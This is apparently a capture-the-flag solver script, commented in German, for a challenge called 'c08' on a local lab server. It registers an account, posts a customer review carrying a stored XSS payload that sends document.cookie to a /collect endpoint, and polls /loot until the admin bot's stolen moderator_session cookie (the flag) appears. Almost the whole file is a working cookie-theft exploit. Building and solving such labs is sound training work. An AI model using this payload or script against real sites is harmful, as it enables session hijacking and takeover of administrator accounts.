#!/usr/bin/env python3
"""c08: Stored XSS in den Kundenstimmen. Als Kunde eine Bewertung mit Payload
posten, der document.cookie an /collect schickt. Der Admin-Bot liest die Seite,
die XSS feuert in seinem Browser und stiehlt sein moderator_session-Cookie (= Flag).
Danach steht die Flag im Exfil-Eingang /loot."""
import re, sys, time, uuid, requests
BASE = sys.argv[1] if len(sys.argv) > 1 else "http://localhost:8080"

s = requests.Session()
s.post(f"{BASE}/register",
       data={"name": "Solver", "email": f"xss-{uuid.uuid4().hex[:8]}@mail.test", "password": "solver123"})

payload = "<script>new Image().src='/collect?c='+encodeURIComponent(document.cookie)</script>"
s.post(f"{BASE}/reviews", data={"body": payload})

for _ in range(20):           # bis ~60 s auf den Bot warten
    time.sleep(3)
    m = re.search(r"KS\{[0-9a-f-]{36}\}", requests.get(f"{BASE}/loot").text)
    if m:
        print(m.group(0))
        break
else:
    sys.exit("keine Flag empfangen – läuft der admin-bot?")
